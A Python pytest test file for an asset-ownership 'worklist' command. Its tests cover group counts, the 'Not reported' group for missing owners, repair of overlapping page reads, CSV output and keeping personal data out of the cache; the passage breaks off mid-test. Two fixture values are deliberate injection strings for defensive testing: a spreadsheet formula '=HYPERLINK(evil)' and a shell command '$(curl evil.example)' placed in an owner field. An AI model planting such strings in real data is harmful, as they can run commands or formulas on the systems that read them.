"""Owner worklist: one exposure's records grouped by who owns them (design/owner-worklist.md).

A worklist is handed to a team as their list, so the ways it can be quietly wrong are the things
pinned here:

- every group says how many records it holds out of how many matched, and the groups add up;
- a record with no owner is in "Not reported": never dropped, never a blank cell, never a group
  named None, and never mistaken for a source that wrote those words;
- the list is whole only when the distinct records read equal the exact count and no rebuild
  landed during the read. A read whose pages overlapped is repaired through single-page reads, and
  when the repair cannot reach a record the list, its groups and every spreadsheet row say so;
- a count that failed is unknown, never zero;
- nothing naming a person reaches the cache or any file but the one that was asked for.

Offline: the API is `_FakeCmdb`, which evaluates the query and can overlap its pages, and every
file lives in a temp directory.
"""
import csv
import json
import os
import re
import sys

import pytest
import pytest_check

from test_connect import _FakeCmdb, load_meridian

FIELDS = {"Asset_Name": "String", "Owner_Name": "String", "Owner_Manager": "String",
          "Owner_Department": "String", "Owner_Email": "List", "Lucidum_Asset_Type": "String",
          "OS": "String", "Risk_Level": "String", "Risk_Score": "Float", "Count_KEV": "Integer",
          "KEV": "List", "Count_Critical_Severity_Vuln": "Integer", "Critical_CVE": "List",
          "Is_Encrypted": "Float", "Team_Owner_SmartLabel": "String", "Online_Compute_SmartLabel": "Binary"}
STAMP = {t: {"rebuiltUtc": "2026-01-01T00:00:00Z", "dagRunId": "run-1"} for t in ("asset", "user")}
NOT_REPORTED = "Not reported"


def check(name, got, want):
    pytest_check.equal(got, want, name)


@pytest.fixture
def m(monkeypatch, tmp_path):
    mod = load_meridian()
    cfg = tmp_path / "cfg"
    cfg.mkdir()
    monkeypatch.setattr(mod, "CFG_DIR", str(cfg))
    monkeypatch.setattr(mod, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(mod, "load_field_map", lambda t, allow_fetch=True: dict(FIELDS))
    monkeypatch.setattr(mod, "_refetch_field_map", lambda t: False)
    monkeypatch.setattr(mod, "ldg_rebuild", lambda: dict(STAMP))
    return mod


def asset(i, dept=None, owner=None, manager=None, score="i", kev=1, kind="Workstation", ident=True, **extra):
    r = {"Asset_Name": "host-%04d" % i, "Count_KEV": kev, "KEV": ["CVE-2024-%04d" % i],
         "Lucidum_Asset_Type": kind, "Risk_Level": "2-medium"}
    if ident:
        r["_id"] = "id-%04d" % i
    if score is not None:
        r["Risk_Score"] = float(i) if score == "i" else float(score)
    for field, v in (("Owner_Department", dept), ("Owner_Name", owner), ("Owner_Manager", manager)):
        if v is not None:
            r[field] = v
    r.update(extra)
    return r


class _NoUpperBound(_FakeCmdb):
    """A stack that answers `<` as though the clause were absent: how this API fails when it does
    not honour an operator."""

    def _clause(self, rec, c):
        return True if c["operator"] == "<" else super()._clause(rec, c)


def world(m, monkeypatch, records, hr="has_data", labels=(), cls=_FakeCmdb, **fake_kw):
    """A fake stack. `hr` is the state `hr` reports, or an exception for it to raise."""
    api = cls(records, **fake_kw)
    api.hr_calls = 0

    def fake_hr(refresh=False):
        api.hr_calls += 1
        if isinstance(hr, Exception):
            raise hr
        return {"state": hr, "systems": [{"system": "Workday"}] if hr != "none_configured" else []}

    monkeypatch.setattr(m, "call", api.call)
    monkeypatch.setattr(m, "hr_sources", fake_hr)
    monkeypatch.setattr(m, "load_labels", lambda allow_fetch=True: [dict(l) for l in labels])
    monkeypatch.setattr(m, "_LABELS_PROVISIONAL", False)
    return api


def run(m, capsys, *argv):
    a = m.build_parser().parse_args(["worklist", *argv])
    capsys.readouterr()
    a.func(a)
    return json.loads(capsys.readouterr().out)


def groups_of(out):
    return {g["group"]: g for g in out["groups"]}


def record_pages(api):
    """Requests that downloaded records: everything but the counts, which ask for a page past the end."""
    return [b for b in api.calls if b["paging"]["page"] != 99999]


def small_fleet():
    """Twelve records in one page. Five have no usable department: three with none, one empty, one
    blank. One source literally wrote the words "Not reported"."""
    depts = ["Finance"] * 4 + ["Legal"] * 2 + [None] * 3 + ["", "   ", "Not reported"]
    recs = [asset(i, dept=d, owner="user%02d" % i, manager="Manager %d" % (i % 3)) for i, d in enumerate(depts)]
    recs[1]["Risk_Score"] = 900.0          # the riskiest Finance record
    del recs[2]["Risk_Score"]              # a Finance record with no score at all
    recs[3]["Risk_Score"] = -5.0           # ...and one scored below zero, which a missing score must not outrank
    recs.append(asset(99, dept="Finance", kev=0))     # not exposed: must never appear
    return recs


def test_groups_add_up_and_say_what_they_cover(m, monkeypatch, capsys):
    """Every group states its records out of the matched total, and the arithmetic is on the page."""
    world(m, monkeypatch, small_fleet())
    out = run(m, capsys, "--exposure", "kev")

    check("only the exposed records match", (out["matched"], out["read"], out["recordsNotRead"]), (12, 12, 0))
    check("grouped + not reported == read", out["grouped"] + out["notReported"], out["read"])
    check("the groups, largest first, with Not reported last",
          [(x["group"], x["records"]) for x in out["groups"]],
          [("Finance", 4), ("Legal", 2), ("Not reported", 1), (None, 5)])
    check("every group says out of how many", {x["ofMatched"] for x in out["groups"]}, {12})
    check("one page that reached the count is whole", (out["complete"], [x["complete"] for x in out["groups"]]),
          (True, [True] * 4))
    check("no repair ran on a clean read", "repair" in out, False)
    check("a row carries its group, and none for a missing one",
          sorted({str(r["group"]) for r in out["rows"]}), ["Finance", "Legal", "None", "Not reported"])
    finance = [r for r in out["rows"] if r["group"] == "Finance"]
    check("inside a group: highest risk first, a missing score last and never as zero",
          [r["Asset_Name"] for r in finance], ["host-0001", "host-0000", "host-0003", "host-0002"])
    check("the key's own counts ride along", out["keyCoverage"]["Owner_Department"], {"with": 9, "without": 3})
    check("...and the other keys' coverage", (out["keyCoverage"]["Owner_Manager"], out["keyCoverage"]["Owner_Name"]),
          ({"with": 12}, {"with": 12}))
    check("the rows say they are records, not machines", "one machine" in out["rowsAreRecords"], True)
    check("the private bookkeeping keys never leave", [k for r in out["rows"] for k in r if k.startswith("_")], [])
    check("the default key is the department", out["by"], "Owner_Department")


def test_no_owner_is_not_reported_never_blank_never_none(m, monkeypatch, capsys):
    """Absent, empty and whitespace-only all land in the one group, and it has no name to collide with."""
    world(m, monkeypatch, small_fleet())
    out = run(m, capsys, "--exposure", "kev")
    g = groups_of(out)

    check("null, empty and blank are one group", (g[None]["records"], g[None].get("notReported")), (5, True))
    check("no group is named None, null or nothing",
          [x["group"] for x in out["groups"] if x["group"] in ("None", "null", "", "none")], [])
    check("a source that WROTE the words is a different group", (g["Not reported"]["records"],
                                                                g["Not reported"].get("notReported")), (1, None))
    check("the absent group is sized by its own count", (g[None]["counted"], g[None]["verified"]), (3, True))
    # The fake answers `exists` for an empty string, so the key's counts and the rows disagree here.
    # That is reported, not smoothed over: the stack is not answering the way the list assumes.
    check("the key's counts disagreeing with the rows is said", out["coverageMismatch"],
          {"grouped": 7, "existsCount": 9, "notReported": 5, "emptyCount": 3})
    check("the absent group says what kind of thing it holds", g[None]["byAssetType"],
          [{"assetType": "Workstation", "records": 5}])
    check("a placeholder a source wrote is counted, not hidden", out["placeholderLabels"], ["Not reported"])

    clean = [r for r in small_fleet() if r.get("Owner_Department") not in ("", "   ")]
    world(m, monkeypatch, clean)
    out = run(m, capsys, "--exposure", "kev")
    check("with no blanks the counts and the rows agree", "coverageMismatch" in out, False)


def test_csv_rows_stand_alone(m, monkeypatch, capsys, tmp_path):
    """The file gets forwarded and the envelope does not, so each row says group, size, total, whole."""
    recs = small_fleet()
    recs[4]["Owner_Department"] = "=HYPERLINK(evil)"
    world(m, monkeypatch, recs)
    path = str(tmp_path / "wl.csv")
    env = run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", path)
    with open(path, encoding="utf-8-sig", newline="") as f:
        rows = list(csv.reader(f))
    head, body = rows[0], rows[1:]

    check("the first four columns", head[:4], ["group", "group_records", "matched_records", "list_complete"])
    check("one row per record", (len(body), env["rowsWritten"]), (12, 12))
    check("no cell is blank", [(i, head[j]) for i, r in enumerate(body) for j, c in enumerate(r) if c == ""], [])
    by_group = {}
    for r in body:
        by_group.setdefault(r[0], []).append(r)
    check("an absent owner prints the words", len(by_group[NOT_REPORTED]), 5)
    check("...and so does the key's own column", {r[head.index("Owner_Department")] for r in by_group[NOT_REPORTED]},
          {NOT_REPORTED})
    check("a source that wrote the words is marked, so the two never read as one",
          len(by_group["Not reported (as written by the source)"]), 1)
    check("each row carries its group's size", {(k, v[0][1]) for k, v in by_group.items()},
          {("Finance", "4"), ("'=HYPERLINK(evil)", "1"), ("Legal", "1"), (NOT_REPORTED, "5"),
           ("Not reported (as written by the source)", "1")})
    check("each row carries the matched total and that the list was whole",
          {(r[2], r[3]) for r in body}, {("12", "yes")})
    check("a formula-shaped group is neutralised", "'=HYPERLINK(evil)" in by_group, True)
    check("a missing score is the words, never a zero or a blank",
          [r[head.index("Risk_Score")] for r in body if r[head.index("Asset_Name")] == "host-0002"], [NOT_REPORTED])
    check("the envelope printed beside it has no rows", ("rows" in env, env["csv"]), (False, os.path.abspath(path)))


def overlapping_fleet(tail_dept="Tail Team", tail_size=40, owners=6):
    """300 exposed records, read as three pages. With `overlap=5` the last ten are on no page."""
    recs = []
    for i in range(300):
        if i >= 300 - tail_size:
            dept = tail_dept
        elif i < 120:
            dept = "Engineering"
        elif i < 170:
            dept = "Sales"
        elif i < 200:
            dept = None
        else:
            dept = "Finance"
        recs.append(asset(i, dept=dept, owner="user%02d" % (i % owners), manager="Manager %d" % (i % 4)))
    return recs


def test_an_overlapping_read_is_repaired_by_counting_each_group(m, monkeypatch, capsys):
    api = world(m, monkeypatch, overlapping_fleet(), overlap=5)
    out = run(m, capsys, "--exposure", "kev")
    g = groups_of(out)

    check("the read came back short and the repair closed it",
          (out["matched"], out["read"], out["recordsNotRead"], out["duplicateRows"]), (300, 300, 0, 10))
    check("the repair says what it did", (out["repair"]["recordsShort"], out["repair"]["recovered"],
                                         out["repair"]["methods"]), (10, 10, ["groupCounts"]))
    check("whole, because the count says so", out["complete"], True)
    check("the short group was found by its own count", (g["Tail Team"]["records"], g["Tail Team"]["counted"]), (40, 40))
    check("every group was checked against its own count", {x["verified"] for x in out["groups"]}, {True})
    check("the groups still add up", out["grouped"] + out["notReported"], 300)
    singles = [b for b in record_pages(api) if b["paging"] == {"page": 0, "recordsPerPage": 100}
               and any(c["operator"] == "==" for grp in b["query"] for c in grp)]
    check("the repair read one page, of the one short group", len(singles), 1)
    check("no record is listed twice", len({r["Asset_Name"] for r in out["rows"]}), 300)


def test_a_short_group_wider_than_a_page_is_sliced_by_score(m, monkeypatch, capsys):
    """The ten missing records are in a group of 130: no single page holds it, so its score range is cut up."""
    recs = overlapping_fleet(tail_dept="Engineering", tail_size=10)
    world(m, monkeypatch, recs, overlap=5)
    out = run(m, capsys, "--exposure", "kev")
    check("recovered", (out["read"], out["complete"], out["repair"]["recovered"]), (300, True, 10))
    check("by counting, then slicing the short group by score", out["repair"]["methods"], ["groupCounts", "scoreSlices"])
    check("the group is whole against its own count", (groups_of(out)["Engineering"]["records"],
                                                      groups_of(out)["Engineering"]["counted"]), (130, 130))


def test_too_many_groups_to_count_slices_the_whole_set(m, monkeypatch, capsys):
    """--by owner here is 60 groups, past what one repair may count, so the set is cut up by score."""
    api = world(m, monkeypatch, overlapping_fleet(owners=60), overlap=5)
    out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    check("recovered without counting a group", (out["read"], out["complete"], out["repair"]["methods"]),
          (300, True, ["scoreSlices"]))
    check("no group claims a count it never had", [x for x in out["groups"] if "counted" in x], [])
    check("the repair read only the slice that was short: two counts for the scores, four for the slices, one page",
          out["repair"]["apiCalls"], 7)
    check("owner grouping asks nothing about HR", (api.hr_calls, "ownerSource" in out), (0, False))


def wide_fleet():
    """2,000 exposed records read as twenty pages; with `overlap=10` the last 190 are on no page.

    The shape a large read had live: a tenth of it missing, spread across every group and through
    the whole score range, with half the records carrying no department at all."""
    recs = []
    for i in range(2000):
        dept = None if i % 2 == 0 else "Team %d" % (i % 8)
        recs.append(asset(i, dept=dept, owner="user%03d" % (i % 300), score=(i * 7919) % 2000))
    return recs


def test_a_large_scattered_shortfall_is_recovered_within_the_budget(m, monkeypatch, capsys):
    world(m, monkeypatch, wide_fleet(), overlap=10)
    out = run(m, capsys, "--exposure", "kev")
    g = groups_of(out)
    check("190 of 2,000 were missing and all of them came back",
          (out["matched"], out["read"], out["repair"]["recordsShort"], out["repair"]["recovered"]),
          (2000, 2000, 190, 190))
    check("whole, by the count", (out["complete"], out["recordsNotRead"]), (True, 0))
    check("no group is wider than a page here, so each was sliced by score, and the absent side too",
          (out["repair"]["methods"], g[None]["records"], g[None]["counted"]), (["groupCounts", "scoreSlices"], 1000, 1000))
    check("inside the budget, which grows with the read", ("outOfBudget" in out["repair"], out["repair"]["apiCalls"]
                                                           <= 5 + m.WORKLIST_REPAIR_CALLS + 3 * 20), (False, True))
    check("no record twice", len({r["Asset_Name"] for r in out["rows"]}), 2000)


def test_a_repair_that_runs_out_of_calls_leaves_a_short_list(m, monkeypatch, capsys):
    world(m, monkeypatch, wide_fleet(), overlap=10)
    monkeypatch.setattr(m, "WORKLIST_REPAIR_CALLS", 12)
    monkeypatch.setattr(m, "WORKLIST_REPAIR_PER_PAGE", 0)
    out = run(m, capsys, "--exposure", "kev")
    check("it stopped, and says so", out["repair"].get("outOfBudget"), True)
    check("some were recovered, not all", 0 < out["repair"]["recovered"] < 190, True)
    check("so the list is short, by exactly what is still missing",
          (out["complete"], out["recordsNotRead"]), (False, 190 - out["repair"]["recovered"]))
    check("the groups add up to what was read, never to what matched",
          (out["grouped"] + out["notReported"], sum(x["records"] for x in out["groups"])), (out["read"], out["read"]))
    short = [x["group"] for x in out["groups"] if x["records"] < x["counted"]]
    check("each group short of its own count says so, and only those",
          [x["group"] for x in out["groups"] if not x["complete"]], short)
    check("...and at least one is", len(short) > 0, True)


def test_score_ranges_that_do_not_add_up_stop_the_repair(m, monkeypatch, capsys):
    """If the slices of a range do not sum to the range, the stack is not answering the comparison,
    and the repair stops and says so instead of spending its calls on ranges that mean nothing."""
    api = world(m, monkeypatch, overlapping_fleet(owners=60), overlap=5, cls=_NoUpperBound)
    out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    check("it says the ranges did not divide", "did not divide" in out["repair"].get("failed", ""), True)
    check("and read no page on the strength of them", [b for b in record_pages(api)
                                                        if b["paging"]["recordsPerPage"] == 100
                                                        and len(b["query"]) > 1], [])
    check("so the list is short, and says so", (out["complete"], out["recordsNotRead"]), (False, 10))


def tied_fleet(owners=60):
    """The ten records the read misses sit among 200 that share one score, so no range splits them.

    A range that cannot be cut is read page by page as a last resort, and that read overlaps like
    any other: here it brings back five of the ten and the other five stay out of reach."""
    recs = overlapping_fleet(owners=owners, tail_dept="Tie Team", tail_size=200)
    for r in recs[100:]:
        r["Risk_Score"] = 500.0     # a score no other record has, so the tie is exactly two full pages
    return recs


def test_a_list_that_stays_short_says_so_everywhere(m, monkeypatch, capsys, tmp_path):
    world(m, monkeypatch, tied_fleet(), overlap=5)
    path = str(tmp_path / "short.csv")
    env = run(m, capsys, "--exposure", "kev", "--by", "owner", "--format", "csv", "--out", path)

    check("five records could not be reached", (env["matched"], env["read"], env["recordsNotRead"]), (300, 295, 5))
    check("so the list is not whole, and says why", (env["complete"], "5 of 300" in env["completeReason"]), (False, True))
    check("the last resort brought back what it could, and the repair says what is left",
          (env["repair"]["recovered"], env["repair"]["unreachable"]), (5, 5))
    check("no group claims to be whole", {x["complete"] for x in env["groups"]}, {False})
    with open(path, encoding="utf-8-sig", newline="") as f:
        rows = list(csv.reader(f))
    col = rows[0].index("list_complete")
    check("every row of the file says the list is short",
          {r[col] for r in rows[1:]}, {"no (5 of 300 matching records not read)"})

    # Few groups: each is compared with its own count, so only the short one is short.
    recs = tied_fleet(owners=6)
    for r in recs[:10]:
        del r["Owner_Department"]
    world(m, monkeypatch, recs, overlap=5)
    out = run(m, capsys, "--exposure", "kev")
    g = groups_of(out)
    check("still short", (out["complete"], out["recordsNotRead"]), (False, 5))
    check("the group that is short says so, by its own count",
          (g["Tie Team"]["records"], g["Tie Team"]["counted"], g["Tie Team"]["complete"]), (195, 200, False))
    check("the groups shown whole by their own counts say that",
          {k: v["complete"] for k, v in g.items() if k != "Tie Team"},
          {"Engineering": True, None: True})


def test_without_record_ids_nothing_is_proven(m, monkeypatch, capsys, tmp_path):
    recs = [asset(i, dept="Finance", ident=False) for i in range(300)]
    world(m, monkeypatch, recs, overlap=5)
    path = str(tmp_path / "noid.csv")
    env = run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", path)
    check("as many rows as matched, and still not whole", (env["read"], env["matched"], env["complete"]), (300, 300, False))
    check("it says why", (env["noRecordIds"], "no `_id`" in env["completeReason"]), (True, True))
    check("no repair was attempted on rows it cannot tell apart", "repair" in env, False)
    with open(path, encoding="utf-8-sig", newline="") as f:
        rows = list(csv.reader(f))
    check("the file says unverified", {r[3] for r in rows[1:]}, {"unverified (records carry no id)"})


def test_a_rebuild_during_the_read_is_not_whole(m, monkeypatch, capsys):
    world(m, monkeypatch, small_fleet())
    later = {t: dict(v, rebuiltUtc="2026-01-02T00:00:00Z") for t, v in STAMP.items()}
    reads = []
    monkeypatch.setattr(m, "ldg_rebuild", lambda: (reads.append(1), dict(STAMP) if len(reads) == 1 else later)[1])
    out = run(m, capsys, "--exposure", "kev")
    check("every record was read", (out["read"], out["matched"]), (12, 12))
    check("but the list is not shown to be whole", (out["complete"], out.get("completeUnverified")), (False, True))
    check("and it says a rebuild is why", "rebuilt its data during the read" in out["completeReason"], True)
    check("a rebuild is worth running again for", "Re-run it" in out["completeReason"], True)
    check("no group claims it either", {x["complete"] for x in out["groups"]}, {False})

    reads.clear()
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {t: {"unknown": "HTTP 403"} for t in ("asset", "user")})
    out = run(m, capsys, "--exposure", "kev")
    check("an unreadable stamp is unverified too, never whole", (out["complete"], out.get("completeUnverified"),
                                                                "could not be read" in out["completeReason"]),
          (False, True, True))
    # A token that cannot read merger runs gets this on every run, so "re-run it" would be advice
    # that never works. It says where to look.
    check("re-running is not promised to fix a stamp that cannot be read",
          ("Re-run it" in out["completeReason"], "`asof`" in out["completeReason"]), (False, True))


def test_over_the_ceiling_there_is_no_worklist(m, monkeypatch, capsys):
    api = world(m, monkeypatch, small_fleet())
    monkeypatch.setattr(m, "LIST_MAX_RECORDS", 5)
    out = run(m, capsys, "--exposure", "kev")
    check("refused with the exact counts", (out["overCeiling"], out["matched"], out["ceiling"]), (True, 12, 5))
    check("no rows and no groups: a slice is not a list", ("rows" in out, "groups" in out, "complete" in out),
          (False, False, False))
    check("no record was downloaded", record_pages(api), [])
    check("it says how to narrow", [n.split(" --")[0] for n in out["narrow"]], ["worklist", "summary", "worklist"])
    check("the key coverage still comes back", out["keyCoverage"]["Owner_Department"]["with"], 9)


def test_a_key_on_no_record_is_unusable_not_one_giant_group(m, monkeypatch, capsys):
    recs = [asset(i, dept="Finance", owner="user%02d" % i) for i in range(6)]
    api = world(m, monkeypatch, recs)
    out = run(m, capsys, "--exposure", "kev", "--by", "manager")
    check("unusable", (out["keyUnusable"], out["matched"]), (True, 6))
    check("with the coverage of the keys that would work",
          (out["keyCoverage"]["Owner_Manager"], out["keyCoverage"]["Owner_Department"], out["keyCoverage"]["Owner_Name"]),
          ({"with": 0, "without": 6}, {"with": 6}, {"with": 6}))
    check("no list and no read", ("rows" in out, "groups" in out, record_pages(api)), (False, False, []))


def test_a_failed_count_is_unknown_never_zero(m, monkeypatch, capsys):
    clean = [r for r in small_fleet() if r.get("Owner_Department") not in ("", "   ")]
    api = world(m, monkeypatch, clean)
    api.fail = lambda body: any(c["operator"] == "empty" for g in body["query"] for c in g)
    out = run(m, capsys, "--exposure", "kev")
    g = groups_of(out)
    check("the count that failed is null", out["keyCoverage"]["Owner_Department"], {"with": 7, "without": None})
    check("and flagged", out["notReportedUnverified"], True)
    check("the group is still built from the rows", (g[None]["records"], "counted" in g[None]), (3, False))
    check("no mismatch is claimed against a count that was never made", "coverageMismatch" in out, False)

    api = world(m, monkeypatch, small_fleet())
    api.fail = lambda body: len(body["query"]) == 1 and body["paging"]["page"] == 99999
    with pytest.raises(Exception):
        run(m, capsys, "--exposure", "kev")
    check("with no matched total there is nothing to say, and nothing is read", record_pages(api), [])


def test_where_the_owner_fields_come_from(m, monkeypatch, capsys):
    """One sentence per `hr` state. Only `none_configured` may say there is no HR system."""
    for state in ("has_data", "configured_no_data", "configured_disabled", "none_configured", "unknown"):
        world(m, monkeypatch, small_fleet(), hr=state)
        src = run(m, capsys, "--exposure", "kev", "--by", "manager")["ownerSource"]
        check("%s: the state is passed on" % state, src["hrState"], state)
        check("%s: only none_configured says there is no HR system" % state,
              "No HR system is configured" in src["note"], state == "none_configured")
    world(m, monkeypatch, small_fleet(), hr=RuntimeError("HTTP 403: no"))
    src = run(m, capsys, "--exposure", "kev")["ownerSource"]
    check("a failed check is unknown", (src["hrState"], "could not be checked" in src["note"],
                                        "not the same as none" in src["note"]), ("unknown", True, True))
    world(m, monkeypatch, small_fleet(), hr="has_data")
    check("with data, the systems are named", run(m, capsys, "--exposure", "kev")["ownerSource"].get("hrSystems"),
          ["Workday"])
    world(m, monkeypatch, small_fleet(), hr="a_state_from_the_future")
    check("a state this code has never heard of is unknown, not none",
          run(m, capsys, "--exposure", "kev")["ownerSource"]["hrState"], "unknown")


def test_refusals_cost_no_request(m, monkeypatch, capsys):
    """No query and no read of the rebuild stamp. (Field metadata is patched here; on a cold cache
    the check that refuses a misspelt field fetches it, which is the one request a refusal can need.)"""
    api = world(m, monkeypatch, small_fleet())
    stamps = []
    monkeypatch.setattr(m, "ldg_rebuild", lambda: (stamps.append(1), dict(STAMP))[1])
    for argv, why in ((["--exposure", "kev", "--by", "Owner_Email"], "multi-valued"),
                      (["--exposure", "kev", "--by", "Owner_Departmnt"], "Owner_Departmnt"),
                      (["--exposure", "kev", "--where", "Risk_Score >= 5"], "Risk_Score")):
        capsys.readouterr()
        with pytest.raises(SystemExit):
            run(m, capsys, *argv)
        check("refused: %s" % " ".join(argv), why in capsys.readouterr().err, True)
    check("and none of them sent anything", api.calls, [])
    check("not even the read of the rebuild stamp, which starts beside the verb", stamps, [])
    with pytest.raises(SystemExit):
        m.build_parser().parse_args(["worklist", "--exposure", "everything"])
    with pytest.raises(SystemExit):
        m.build_parser().parse_args(["worklist"])
    capsys.readouterr()


def test_count_only_reads_no_record(m, monkeypatch, capsys):
    api = world(m, monkeypatch, overlapping_fleet())
    out = run(m, capsys, "--exposure", "kev", "--count-only")
    check("the counts and the size of the read", (out["matched"], out["readSize"]), (300, {"records": 300, "pages": 3}))
    check("no rows, no groups, no claim about completeness", [k for k in ("rows", "groups", "complete") if k in out], [])
    check("no record downloaded, and HR not asked", (record_pages(api), api.hr_calls), ([], 0))


def test_where_narrows_the_exposure_and_the_other_exposures(m, monkeypatch, capsys):
    recs = [asset(0, dept="Finance", kev=2, Count_Critical_Severity_Vuln=1),
            asset(1, dept="Finance", kev=0, Count_Critical_Severity_Vuln=3, Critical_CVE=["CVE-2025-1"]),
            asset(2, dept="Legal", kev=1, Risk_Level="3-high"),
            asset(3, dept="Legal", kev=0, Risk_Level="3-high")]
    world(m, monkeypatch, recs)
    out = run(m, capsys, "--exposure", "kev", "--where", "Owner_Department == String Finance")
    check("--where is ANDed with the exposure", ([r["Asset_Name"] for r in out["rows"]], out["where"]),
          (["host-0000"], ["Count_KEV >= Integer 1", "Owner_Department == String Finance"]))
    out = run(m, capsys, "--exposure", "critical")
    check("critical", sorted(r["Asset_Name"] for r in out["rows"]), ["host-0000", "host-0001"])
    check("...with its own columns", out["rows"][0].keys() >= {"Count_Critical_Severity_Vuln", "Critical_CVE"}, True)
    out = run(m, capsys, "--exposure", "risk")
    check("risk is the tier word, not the ordinal", sorted(r["Asset_Name"] for r in out["rows"]), ["host-0002", "host-0003"])
    world(m, monkeypatch, [asset(0, kev=0)])
    out = run(m, capsys, "--exposure", "kev")
    check("nothing matching is an empty, whole list", (out["matched"], out["rows"], out["groups"], out["complete"]),
          (0, [], [], True))


def test_a_row_carries_the_same_findings_as_a_profile(m, monkeypatch, capsys):
    rec = asset(7, dept="Finance", kev=3, Count_Critical_Severity_Vuln=2, Is_Encrypted=0.0, OS="Windows 7",
                Risk_Level="3-high")
    world(m, monkeypatch, [rec])
    row = run(m, capsys, "--exposure", "kev")["rows"][0]
    monkeypatch.setattr(m, "resolve", lambda *a, **k: {"totalRecords": 1, "data": [rec]})
    prof = m.build_profile("host-0007", "asset")
    check("the fixture has something to find", len(prof["findings"]) >= 4, True)
    check("the row's findings are the profile's", row["findings"], prof["findings"])
    check("and its recommended actions", row["recommendations"], prof["recommendations"])
    check("the rules read the raw record: the unencrypted finding survives", "Asset is not encrypted at rest." in row["findings"], True)

    # Open question 6 of the design: under --exposure risk, a row whose only signal is its tier
    # read "In the top risk tier" beside "No immediate action required".
    world(m, monkeypatch, [asset(8, dept="Finance", kev=0, Risk_Level="3-high")])
    row = run(m, capsys, "--exposure", "risk")["rows"][0]
    check("a row listed for its tier alone carries the tier as its finding", row["findings"],
          ["In the top risk tier (3-high)."])
    check("...and is not handed to a team as needing no action",
          (any("No immediate action" in x for x in row["recommendations"]),
           any("driving this asset's risk score" in x for x in row["recommendations"])), (False, True))


def test_nothing_naming_a_person_is_kept(m, monkeypatch, capsys, tmp_path):
    """The rows name people. The only place they may land is the file that was asked for."""
    monkeypatch.delenv("MERIDIAN_NO_CACHE", raising=False)     # so a cache write WOULD land, and be seen
    puts = []
    real_put = m.rescache_put
    monkeypatch.setattr(m, "rescache_put", lambda kind, value, **k: (puts.append(kind), real_put(kind, value, **k))[1])
    world(m, monkeypatch, overlapping_fleet(owners=60), overlap=5)
    outdir = tmp_path / "deliver"
    outdir.mkdir()
    run(m, capsys, "--exposure", "kev")
    run(m, capsys, "--exposure", "kev", "--by", "owner", "--format", "csv", "--out", str(outdir / "a.csv"),
        "--json-out", str(outdir / "a.json"))
    run(m, capsys, "--exposure", "kev", "--by", "manager", "--count-only")
    run(m, capsys, "--exposure", "kev", "--by", "owner", "--split-dir", str(outdir / "split"))

    check("nothing was put in the aggregate cache", puts, [])
    kept = {}
    for root, _, files in os.walk(m.CFG_DIR):
        for name in files:
            with open(os.path.join(root, name), "rb") as f:
                kept[name] = f.read().decode("utf-8", "replace")
    leaked = sorted(name for name, text in kept.items()
                    if any(s in text for s in ("user0", "Manager ", "host-0", "Tail Team")))
    check("no file in the config directory names an owner, a manager, an asset or a group", leaked, [])
    check("no snapshot, alert state or cache file appeared",
          sorted(n for n in kept if n.startswith(("rescache", "snapshots", "alertstate"))), [])
    check("the two files and the folder asked for are the only things written",
          sorted(os.listdir(str(outdir))), ["a.csv", "a.json", "split"])
    check("...and the folder holds a file per owner and the index, nothing more",
          (len(os.listdir(str(outdir / "split"))), [n for n in os.listdir(str(outdir / "split"))
                                                    if not re.fullmatch(r"\d{3}-user\d\d\.csv|index\.csv", n)]), (61, []))


def test_files_carry_everything_and_the_printed_envelope_does_not(m, monkeypatch, capsys, tmp_path):
    world(m, monkeypatch, overlapping_fleet(owners=60))
    path = str(tmp_path / "wl.json")
    env = run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", path)
    with open(path, encoding="utf-8") as f:
        full = json.load(f)
    check("the file has every group and every row", (len(full["groups"]), len(full["rows"])), (60, 300))
    check("the file says what it is, for `report`", (full["generated"], full["complete"], "dataCurrency" in full),
          ("worklist", True, True))
    check("what is printed has no rows", ("rows" in env, env["rowsWritten"], env["jsonOut"]),
          (False, 300, os.path.abspath(path)))
    check("and only the largest groups, saying how many were left out",
          (len(env["groups"]), env["groupsOmitted"]), (m.WORKLIST_ENVELOPE_GROUPS, 20))

    recs = overlapping_fleet(owners=60)
    for r in recs[:3]:
        del r["Owner_Name"]
    world(m, monkeypatch, recs)
    env = run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", path)
    check("Not reported is never one of the groups left out",
          [g["records"] for g in env["groups"] if g.get("notReported")], [3])

    world(m, monkeypatch, small_fleet())
    out = run(m, capsys, "--exposure", "kev")
    check("with no file, the rows are printed", len(out["rows"]), 12)


def test_json_out_is_checked_before_anything_is_spent(m, monkeypatch, capsys, tmp_path):
    api = world(m, monkeypatch, small_fleet())
    for target, why in ((str(tmp_path / "wl.txt"), ".json"),
                        (os.path.join(m.CFG_DIR, "stacks.json"), "refus")):
        monkeypatch.setattr(sys, "argv", ["meridian.py", "worklist", "--exposure", "kev", "--json-out", target])
        capsys.readouterr()
        with pytest.raises(SystemExit) as e:
            m.main()
        err = capsys.readouterr().err
        check("refused %s" % os.path.basename(target), (e.value.code, why in err), (2, True))
        check("...and not written", os.path.exists(target), False)
    check("no request was made for either", api.calls, [])


def test_hints_never_become_attribution(m, monkeypatch, capsys, tmp_path):
    label = {"name": "Team Owner", "field": "Team_Owner_SmartLabel", "table": "asset", "type": "String",
             "purpose": "", "queryable": True}
    other = {"name": "Crown Jewels", "field": "Online_Compute_SmartLabel", "table": "asset", "type": "Binary",
             "purpose": "", "queryable": True}
    recs = [asset(0, owner="user00", manager="manager00@example.com"),
            asset(1, owner="user01", manager="Manager One"),
            asset(2, Team_Owner_SmartLabel="Platform"),
            asset(3, Team_Owner_SmartLabel="Platform"),
            asset(4, owner="$(curl evil.example)", manager="Manager One")]
    world(m, monkeypatch, recs, labels=(label, other))
    out = run(m, capsys, "--exposure", "kev", "--by", "manager")
    check("the stack's own ownership labels are named, with how many of the unowned carry one",
          (out["candidateOwnerFields"]["fields"], out["candidateOwnerFields"]["notReportedCarryingOne"]),
          (["Team_Owner_SmartLabel"], 2))
    check("...and nothing was grouped by them", (out["by"], groups_of(out)[None]["records"]), ("Owner_Manager", 2))
    check("two forms of a manager's name are flagged, not merged",
